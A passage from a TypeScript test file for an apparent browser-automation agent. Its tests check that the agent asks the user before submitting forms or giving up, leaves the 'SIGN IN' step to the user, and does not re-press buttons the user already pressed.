  assert.doesNotMatch(other.model.asked[0].messages.at(-1)?.content ?? "", /Never guess an age/);
});

test("it asks before it gives up over a choice, but never twice, and not after a no", { skip }, async () => {
  const givesUp = { name: "finish", args: { is_done: false, summary: "3A is full", still_to_do: "book", your_step: "Tell me if a waiting list is fine, or another day.", files: [] } };
  const first = start([givesUp, { name: "ask_user", args: { question: "Waiting list 5, or RAC a day later?" } }, givesUp], { ask: async () => "RAC" }, "Book it");
  assert.equal((await first.result).isDone, false);
  assert.match(first.model.asked[1].messages.at(-1)?.content ?? "", /Ask it now with ask_user/);
  assert.equal(first.model.asked.length, 3);
});

test("signing in is left to the user, who is not asked for a yes first", { skip }, async () => {
  const { surface, pressed } = orderForm();
  const asked: { kind: string; text: string }[] = [];
  const looks = ["open", "open", "clear", "clear", "clear", "clear", "clear"] as const;
  let at = 0;
  const site: Surface = { ...surface, facts: async () => ({ tag: "button", type: "submit", label: "SIGN IN", form: { isSearch: false, fields: 2, empty: [], submit: "SIGN IN", asks: ["User Name (text)", "Password (password)"] } }), circle: async (mark) => (mark ? looks[Math.min(at++, looks.length - 1)] : "clear") };
  const { model, result } = start([submit, done], { ask: async ({ kind, text }, settled) => { asked.push({ kind, text }); return await settled ?? "no"; } }, "Book it", [], "", { surface: site });
  await result;
  assert.deepEqual([asked, pressed], [[{ kind: "takeover", text: "Check it, and press “SIGN IN” yourself" }], []]);
  assert.match(model.asked[1].messages.at(-1)?.content ?? "", /The user says it is done/);
});

test("a yes can be given on the page itself, and the start of a booking they asked for needs none", { skip }, async () => {
  const { surface, pressed } = orderForm();
  const marks: (Mark | null)[] = [];
  const onPage: Surface = { ...surface, ask: async (mark) => { marks.push(mark); return "yes"; } };
  const form = start([submit, done], { ask: async (_, settled) => await settled ?? "no" }, "Order a pizza", [], "", { surface: onPage });
  await form.result;
  assert.deepEqual([pressed, marks[0]?.number, marks[0]?.words.other, marks[0]?.picks?.map(({ says }) => says)], [[true], 1, "Submit the form with “Submit order”?", ["yes", "no"]]);
  for (const [leads, questions] of [[true, 0], [false, 1]] as const) {
    const asked: string[] = [];
    const list: Surface = { ...surface, facts: async () => ({ tag: "button", type: "button", label: "Book Now", form: null }) };
    const booking = start([submit, done], { ask: async ({ text }) => { asked.push(text); return "yes"; } }, "Book a train ticket\nBook a train ticket to Pune", [], "", { surface: list, judge: judges(leads).judge, said: "Book a train ticket to Pune" });
    await booking.result;
    assert.equal(asked.length, questions, `${leads}`);
  }
});

test("a button they pressed themselves is not pressed again, and that is no refusal", { skip }, async () => {
  const { surface, pressed } = orderForm();
  const { result, model } = start([submit, done], { ask: async (_, settled) => await settled ?? "no" }, "Order a pizza", [], "", { surface: { ...surface, ask: async () => THEIRS } });
  await result;
  assert.deepEqual(pressed, []);
  const heard = JSON.stringify(model.asked);
  assert.match(heard, /pressed it themselves/);
  assert.doesNotMatch(heard, /The user said NO/);
});
